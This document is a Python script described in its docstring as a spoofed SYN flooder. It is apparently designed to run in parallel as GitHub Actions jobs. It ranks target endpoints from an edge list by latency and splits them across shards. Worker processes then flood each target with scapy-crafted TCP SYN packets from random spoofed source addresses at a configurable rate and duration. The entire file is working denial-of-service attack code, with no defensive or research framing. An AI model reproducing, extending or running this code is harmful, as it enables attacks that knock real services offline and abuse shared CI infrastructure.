"""Spoofed SYN flooder for a shard of the edge list. GHA-job friendly."""
import os, random, socket, subprocess, sys, time

SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = int(os.environ.get("SHARDS", "20"))
DURATION = int(os.environ.get("DURATION", "900"))
RATE = int(os.environ.get("RATE", "20000"))
WORKERS = int(os.environ.get("WORKERS", "4"))
EDGES = os.environ.get("EDGES", "edges.txt")

def log(*a): print(*a, flush=True)

def rtt(ip, port):
    t = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=3)
        s.close()
        return (time.time() - t) * 1000
    except Exception:
        return 9999

rows = []
for line in open(EDGES):
    line = line.strip()
    if not line:
        continue
    ep = line.split("\t")[0]
    ip, _, port = ep.partition(":")
    rows.append((ip, int(port)))

# rank by our real path latency, keep the fastest 24, take our slice
ranked = sorted(((rtt(ip, p), ip, p) for ip, p in rows), key=lambda x: x[0])[:24]
mine = [r for i, r in enumerate(ranked) if i % SHARDS == SHARD]
if not mine:
    log(f"shard {SHARD} empty"); sys.exit(0)
log(f"shard {SHARD}: {[(r[1], r[2], round(r[0])) for r in mine]}")

from scapy.all import IP, TCP, send

per = max(RATE // max(len(mine), 1), 500)

def worker(tgt, secs, pps):
    ip, port = tgt
    sent, end = 0, time.time() + secs
    delay = 1.0 / pps
    while time.time() < end:
        try:
            send(IP(src=f"{random.randint(1,223)}.{random.randint(0,255)}."
                        f"{random.randint(0,255)}.{random.randint(1,254)}") /
                 TCP(sport=random.randint(1024, 65535), dport=port, flags="S",
                     seq=random.randint(0, 2**32 - 1)),
                 verbose=0)
            sent += 1
        except Exception:
            pass
        time.sleep(delay)

import multiprocessing as mp
procs = []
for tgt in mine:
    w = min(WORKERS, len(mine))
    for _ in range(w):
        p = mp.Process(target=worker, args=(tgt, DURATION, max(per // w, 200)))
        p.start()
        procs.append(p)

end = time.time() + DURATION
while time.time() < end:
    time.sleep(20)
    log(f"t+{int(DURATION - (end - time.time()))}s alive={sum(p.is_alive() for p in procs)}")
for p in procs:
    p.join(timeout=5)
log("done")
